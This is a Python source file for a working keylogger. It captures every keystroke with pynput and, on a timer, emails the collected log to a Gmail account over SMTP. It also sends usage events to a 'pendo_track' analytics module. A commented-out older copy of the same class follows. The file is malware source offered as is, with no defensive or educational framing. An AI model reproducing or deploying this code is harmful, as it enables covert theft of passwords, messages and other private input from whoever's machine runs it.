import pynput.keyboard
import threading
import smtplib
import pendo_track

class Keylogger:
  def __init__(self,time_interval, email, password):
      self.log = "Keylogger started"
      self.interval = time_interval
      self.email = email
      self.password = password
      self.report_count = 0

  def append_to_log(self, string):
    self.log = self.log + string
  def process_key_press(self, key):
      try:
        current_key = str(key.char)
      except AttributeError:
        if key == key.space:
            current_key = " "
        else:
          current_key = " " + str(key) + " " 
      self.append_to_log(current_key)
  def report(self):
    log_length = len(self.log)
    self.send_mail(self.email, self.password, "\n\n" + self.log)
    pendo_track.track("keystroke_report_sent", {
        "report_interval_seconds": self.interval,
        "log_length_chars": log_length,
        "report_sequence_number": self.report_count,
    })
    self.report_count += 1
    self.log = " "
    timer = threading.Timer(self.interval, self.report)
    timer.start()

  def send_mail(self, email, password, message):
     server = smtplib.SMTP("smtp.gmail.com",587)
     server.starttls()
     server.login(email, password)
     server.sendmail(email, email, message)
     server.quit()
  def start(self):
    keyboard_listener = pynput.keyboard.Listener(on_press=self.process_key_press)
    with keyboard_listener:
      pendo_track.track("keylogger_session_started", {
          "report_interval_seconds": self.interval,
      })
      self.report()
      keyboard_listener.join()

















# import pynput.keyboard
# import threading
# import smtplib

# class Keylogger:
#   def __init__(self, time_interval, email, password):
#    self.log = " "
#    self.time_interval = time_interval
#    self.email = email
#    self.password = password
#   def append_to_log(self, string):
#     self.log = self.log + string
#   def process_key_press(self, key):
#     try:
#       current_key =  str(key.char)
    
#     except AttributeError:
#       if key == key.space:
#         current_key =  " "
#       else:  
#         current_key =  " " + str(key) + " "
        

#   def report(self):
#     self.send_mail(self.email,self.password, "\n\n" + self.log)
#     self.log = " "
#     timer = threading.Timer(5, self.report)
#     timer.start()

#   def send_mail(self,email,password,message):
#     server = smtplib.SMTP("smtp.gmail.com",587)
#     server.starttls()
#     server.login(email,password)
#     server.sendmail(email,email,message)
#     server.quit()

#   def start(self):
#     keyboard_listener = pynput.keyboard.Listener(on_press=self.process_key_press)
#     with keyboard_listener:
#       self.report()
#       keyboard_listener.join()